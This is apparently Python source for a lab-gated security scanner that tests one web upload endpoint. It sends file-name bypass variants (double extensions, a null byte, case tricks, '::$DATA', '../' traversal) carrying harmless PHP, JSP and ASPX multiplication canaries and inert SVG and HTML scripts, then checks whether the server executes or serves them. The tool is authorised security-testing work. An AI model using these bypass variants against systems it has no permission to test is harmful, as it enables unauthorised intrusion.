"""[EXPLOIT: lab-only] upload-validation-matrix — which file names, types and
contents does ONE upload endpoint accept, and what happens to them?
(CWE-434, CWE-79, CWE-22)

Gate (core/lab_gate.py, before the first request): env LAB=1; a
non-loopback target also needs LAB_REMOTE_ACK=<written authorisation>.
Uploads change state, so either --delete or --keep-files is required.

Niche vs existing code: upload_surface_check only finds upload forms;
exploit_playbooks `file-upload` proves one PHP canary. This skill replays
your own captured upload with about 20 names and contents and follows each
accepted file: is it served, as what, and is it executed?

Files are harmless. "Code" is one multiplication of two random numbers;
only a server that runs it can answer with the product. Script content is
an inert comment. File names are random, so nothing is overwritten.
Server configuration files (.htaccess, web.config) are never uploaded,
because an accepted one would change the target.

Verdicts:
  executed      the product came back (L3, critical)
  traversal     a ../ name landed outside the upload directory (L3)
  active-content SVG or HTML is served inline with an active type (L2)
  accepted      a risky name was stored, no effect seen (L1)
The baseline upload must work; otherwise there is no claim. Files that could
not be deleted are listed on stderr and in the report.

Exit: 0 report written; 2 refused / input error.
"""
from __future__ import annotations

import argparse
import re
import secrets
import sys
import urllib.parse
from difflib import SequenceMatcher
from pathlib import Path

sys.path.insert(0, str(Path(__file__).resolve().parents[1] / "core"))
from findings import make_finding, write_findings  # noqa: E402
from http_probe import BudgetExceeded, Probe, parse_raw_request  # noqa: E402
import lab_gate  # noqa: E402

TOOL = "upload-validation-matrix"
SCHEMA = "secai.upload-validation-matrix/1"
BUDGET = 90
PNG = bytes.fromhex("89504e470d0a1a0a0000000d49484452000000010000000108060000001f15c4890000000d49444154789c6360000002"
                    "000001e221bc330000000049454e44ae426082")
ACTIVE_TYPES = ("image/svg+xml", "text/html", "application/xhtml+xml", "text/xml", "application/xml")


def parse_upload(raw: str, scheme: str) -> dict:
    """Captured multipart request -> {url, headers, fields, file_field}."""
    req = parse_raw_request(raw, scheme)
    ct = next((v for k, v in req["headers"].items() if k.lower() == "content-type"), "")
    m = re.search(r'boundary="?([^";]+)"?', ct)
    if req["method"] not in ("POST", "PUT") or "multipart/form-data" not in ct or not m:
        raise ValueError("a multipart/form-data upload request is expected")
    fields, file_field = [], None
    for part in req["body"].decode("utf-8", "replace").split("--" + m.group(1))[1:]:
        head, _, data = part.lstrip("\n").partition("\n\n")
        n = re.search(r'\bname="([^"]*)"', head)
        if not n:
            continue
        if "filename=" in head:
            file_field = file_field or n.group(1)
        else:
            fields.append((n.group(1), data[:-1] if data.endswith("\n") else data))
    if not file_field:
        raise ValueError("the captured request contains no file part")
    headers = {k: v for k, v in req["headers"].items() if k.lower() != "content-type"}
    return {"url": req["url"], "method": req["method"], "headers": headers, "fields": fields, "file_field": file_field}


def variants(tok: str, a: int, b: int) -> list[tuple[str, str, str, bytes]]:
    """(label, file name, declared type, content)."""
    t = tok.encode()
    php = b"<?php echo %d*%d; ?>" % (a, b) + t
    srv = b"<%%= %d*%d %%>" % (a, b) + t
    svg = b'<svg xmlns="http://www.w3.org/2000/svg"><script>/*' + t + b"*/</script></svg>"
    page = b"<html><script>/*" + t + b"*/</script></html>"
    img = "image/png"
    out = [("ext-" + e, f"{tok}.{e}", img, php) for e in ("php", "phtml", "php5", "phar", "pht")]
    return out + [
        ("ext-case", f"{tok}.pHp", img, php), ("double-ext", f"{tok}.php.png", img, php),
        ("reverse-double-ext", f"{tok}.png.php", img, php), ("trailing-dot", f"{tok}.php.", img, php),
        ("trailing-space", f"{tok}.php ", img, php), ("null-byte", f"{tok}.php%00.png", img, php),
        ("semicolon", f"{tok}.php;.png", img, php), ("data-stream", f"{tok}.php::$DATA", img, php),
        ("ext-jsp", f"{tok}.jsp", img, srv), ("ext-aspx", f"{tok}.aspx", img, srv),
        ("magic-bytes", f"{tok}m.phtml", "image/gif", b"GIF89a" + php),
        ("svg-script", f"{tok}.svg", "image/svg+xml", svg), ("html-file", f"{tok}.html", "text/html", page),
        ("html-as-png", f"{tok}h.png", img, page), ("traversal", f"../{tok}t.png", img, PNG + t),
        ("any-extension", f"{tok}.secai", "application/octet-stream", t)]


class Uploader:
    def __init__(self, up: dict, probe: Probe, fetch: "str | None", delete: "str | None", success: "str | None"):
        self.up, self.probe, self.fetch, self.delete, self.success = up, probe, fetch, delete, success
        self.session = {k: v for k, v in up["headers"].items() if k.lower() in ("cookie", "authorization")}
        self.base, self.left = None, []

    def send(self, name: str, ctype: str, data: bytes) -> dict:
        b = "secai" + secrets.token_hex(10)
        body = b"".join(f'--{b}\r\nContent-Disposition: form-data; name="{k}"\r\n\r\n{v}\r\n'.encode()
                        for k, v in self.up["fields"])
        body += (f'--{b}\r\nContent-Disposition: form-data; name="{self.up["file_field"]}"; filename="{name}"\r\n'
                 f"Content-Type: {ctype}\r\n\r\n").encode() + data + f"\r\n--{b}--\r\n".encode()
        return self.probe.send(self.up["url"], self.up["method"],
                               {**self.up["headers"], "Content-Type": f"multipart/form-data; boundary={b}"}, body)

    @staticmethod
    def _shape(r: dict, name: str) -> str:
        return re.sub(r"[0-9a-f]{6,}|\d+", "#", r["body"].replace(name, "NAME"))[:4000]

    def accepted(self, r: dict, name: str) -> bool:
        if r["status"] is None or r["status"] >= 400:
            return False
        if self.success:
            return self.success in r["body"]
        if self.base is None:
            return True
        base, base_name = self.base
        return r["status"] == base["status"] and SequenceMatcher(
            None, self._shape(base, base_name), self._shape(r, name), autojunk=False).ratio() >= 0.75

    def stored_url(self, r: dict, name: str) -> "str | None":
        """URL from the answer when it stays on the same host, else the --fetch template."""
        host = urllib.parse.urlsplit(self.up["url"]).netloc
        for u in re.findall(r"[\"'(=\s](https?://[^\"'()\s<>]+|/[^\"'()\s<>]*[^\"'()<>\\]*?)[\"')]", r["body"].replace("\\/", "/")):
            full = urllib.parse.urljoin(self.up["url"], u) if "/../" not in u else \
                "{0.scheme}://{0.netloc}".format(urllib.parse.urlsplit(self.up["url"])) + u
            if urllib.parse.urlsplit(full).netloc == host and re.search(r"\.\w+[^/]*$", u):
                return full
        return self.fetch.replace("{name}", name) if self.fetch else None

    def get(self, url: str) -> dict:
        same = urllib.parse.urlsplit(url).netloc == urllib.parse.urlsplit(self.up["url"]).netloc
        return self.probe.send(url.replace(" ", "%20"), headers=self.session if same else {})

    def remove(self, url: "str | None", name: str) -> None:
        if not self.delete:
            self.left.append(url or name)
            return
        method, _, tpl = self.delete.rpartition(" ")
        last = url.rsplit("/", 1)[-1] if url else name
        target = tpl.replace("{name}", last)
        if url and "{name}" in tpl and url.rsplit("/", 1)[0] != tpl.rsplit("/", 1)[0] and tpl.endswith("/{name}"):
            target = url  # landed in another directory
        r = self.probe.send(target.replace(" ", "%20"), method or "DELETE", self.session)
        if r["status"] is None or r["status"] >= 400:
            self.left.append(url or name)


def audit(url: str, obs: dict) -> tuple[list[dict], dict]:
    """Pure: {baseline_ok, accepted, executed, active, traversal, left} (each a list of
    {label, name, url, request, response}) -> (rows, meta)."""
    names = {k: [x["label"] for x in obs[k]] for k in ("accepted", "executed", "active", "traversal")}
    meta = {"url": url, "schema": SCHEMA, "accepted": names["accepted"], "executed": names["executed"],
            "active_content": names["active"], "traversal": bool(names["traversal"]), "left_behind": obs["left"],
            "tried": obs["tried"]}
    common = {"tool": TOOL, "target_url": url, "lab_only": True, "status": "confirmed"}
    fix = ("Allow a short list of extensions, decide the type from the content, re-encode images, store files under a random "
           "name outside the web root, and serve them from another host with nosniff and Content-Disposition: attachment.")
    rows = []

    def add(kind, title, sev, cwe, text, level):
        x = obs[kind][0]
        rows.append(make_finding(
            **common, title=f"{title} on {url}", severity=sev, cwe=cwe, description=f"{text} Variants: {', '.join(names[kind])}.",
            recommendation=fix, request=x["request"], response=x["response"], poc=f"file name {x['name']!r} -> {x['url']}",
            evidence_kind="differential", verdict=level, confidence=1.0 if level == 3 else 0.7,
            extra={"category": "PROVEN" if level == 3 else "LEAD", "safety_class": "state-changing", "variants": names[kind]}))
    if obs["executed"]:
        add("executed", "Uploaded file is executed", "critical", "CWE-434",
            "The server ran the uploaded multiplication and returned its result.", 3)
    if obs["traversal"]:
        add("traversal", "File name escapes the upload directory", "high", "CWE-22",
            "A name with ../ was stored one directory higher and served from there.", 3)
    if obs["active"]:
        add("active", "Uploaded active content is served inline", "medium", "CWE-79",
            "A file with script content is served with an active content type and without attachment or sandbox. Confirm in a "
            "browser on which host the script would run.", 2)
    risky = [x for x in obs["accepted"] if x["label"] not in names["executed"] + names["active"] + names["traversal"]]
    if risky and not obs["executed"]:
        obs, names = {**obs, "risky": risky}, {**names, "risky": [x["label"] for x in risky]}
        add("risky", "Risky file names are accepted", "low", "CWE-434", "Stored, but no execution or active rendering was seen.", 1)
    if not rows:
        why = (f"None of {obs['tried']} variants was accepted." if obs["baseline_ok"] else
               "The baseline (a small valid PNG with your captured request) was not accepted, so nothing can be compared.")
        common["status"] = "confirmed" if obs["baseline_ok"] else "unconfirmed"
        rows.append(make_finding(**common, title=f"No upload weakness shown on {url}", severity="info", description=why,
                                 evidence_kind="request-response", finding_class="posture", verdict=0, confidence=1.0,
                                 extra={"category": "CLEAR" if obs["baseline_ok"] else "MISC"}))
    return rows, meta


def main(argv: "list[str] | None" = None) -> int:
    ap = argparse.ArgumentParser(description="[EXPLOIT: lab-only] upload-validation-matrix: file name, type and content "
                                             "variants for one upload endpoint. Requires env LAB=1.")
    ap.add_argument("--request", required=True, help="file with your captured multipart upload request")
    ap.add_argument("--scheme", choices=["https", "http"], default="https")
    ap.add_argument("--fetch", help="URL template of stored files, e.g. https://host/uploads/{name}")
    ap.add_argument("--delete", help="cleanup, e.g. 'DELETE https://host/uploads/{name}'")
    ap.add_argument("--keep-files", action="store_true", help="accept that uploaded test files stay on the target")
    ap.add_argument("--success-text", help="text that only a successful upload answer contains")
    ap.add_argument("--out", default="upload_validation_matrix.json")
    args = ap.parse_args(argv)

    def bad(msg) -> int:
        print(f"[{TOOL}] input error: {msg}", file=sys.stderr)
        return 2
    try:
        up = parse_upload(Path(args.request).read_text(encoding="latin-1"), args.scheme)
    except (OSError, ValueError) as exc:
        return bad(exc)
    if not args.delete and not args.keep_files:
        return bad("add --delete to clean up, or --keep-files to accept that test files stay")
    gate = {}
    for u in (up["url"], args.fetch, args.delete.rpartition(" ")[2] if args.delete else None):
        if u:
            refused, g = lab_gate.check(u, TOOL)
            if refused is not None:
                return refused
            gate = gate or g
    probe = Probe(BUDGET, user_agent="secai-upload-lab")
    x = Uploader(up, probe, args.fetch, args.delete, args.success_text)
    obs: dict = {"baseline_ok": False, "accepted": [], "executed": [], "active": [], "traversal": [], "tried": 0, "left": x.left}
    first = f"secai{secrets.token_hex(6)}.png"
    r = x.send(first, "image/png", PNG)
    if x.accepted(r, first):
        obs["baseline_ok"] = True
        x.remove(x.stored_url(r, first), first)
        x.base = (r, first)
        tok, a, b = "secai" + secrets.token_hex(6), 1000 + secrets.randbelow(9000), 1000 + secrets.randbelow(9000)
        try:
            for label, name, ctype, data in variants(tok, a, b):
                obs["tried"] += 1
                r = x.send(name, ctype, data)
                if not x.accepted(r, name):
                    continue
                url = x.stored_url(r, name)
                got = x.get(url) if url else None
                if label == "traversal":
                    base = (args.fetch or url or "").replace("/../", "/").rsplit("/", 1)[0].rsplit("/", 1)[0]
                    up_one = x.get(f"{base}/{name[3:]}") if base.startswith("http") else None
                    if up_one and up_one["status"] == 200 and tok in up_one["body"]:
                        url, got = up_one["url"], up_one
                        obs["traversal"].append({"label": label, "name": name, "url": url, "request": r["request"],
                                                 "response": f"HTTP 200 from {url}"})
                    elif not got or tok not in got["body"] or "/../" not in (url or ""):
                        x.remove(url, name)
                        continue  # the server dropped the ../ part
                row = {"label": label, "name": name, "url": url, "request": r["request"],
                       "response": f"HTTP {got['status']} {got['headers'].get('content-type', '')}\n{got['body'][:200]}" if got
                       else f"HTTP {r['status']}\n{r['body'][:200]}"}
                obs["accepted"].append(row)
                if got and got["status"] == 200:
                    h = got["headers"]
                    if str(a * b) in got["body"] and f"{a}*{b}" not in got["body"]:
                        obs["executed"].append(row)
                    elif label in ("svg-script", "html-file", "html-as-png") and tok in got["body"] and \
                            h.get("content-type", "").split(";")[0].strip().lower() in ACTIVE_TYPES and \
                            "attachment" not in h.get("content-disposition", "").lower() and \
                            "sandbox" not in h.get("content-security-policy", "").lower():
                        obs["active"].append(row)
                x.remove(url, name)
        except BudgetExceeded:
            x.left.append("(request budget used up; check the upload directory)")
    rows, meta = audit(up["url"], obs)
    meta.update(gate)
    meta.update({"requests": probe.sent, "safety_class": "state-changing", "tier": "exploit-lab", "lab_only": True})
    write_findings(args.out, rows, meta)
    print(f"{TOOL}: accepted={len(meta['accepted'])} executed={meta['executed']} ({probe.sent} requests) -> {args.out}")
    if x.left:
        print(f"[{TOOL}] {len(x.left)} test file(s) left behind, delete them by hand: {', '.join(x.left[:10])}", file=sys.stderr)
    return 0


if __name__ == "__main__":
    raise SystemExit(main())
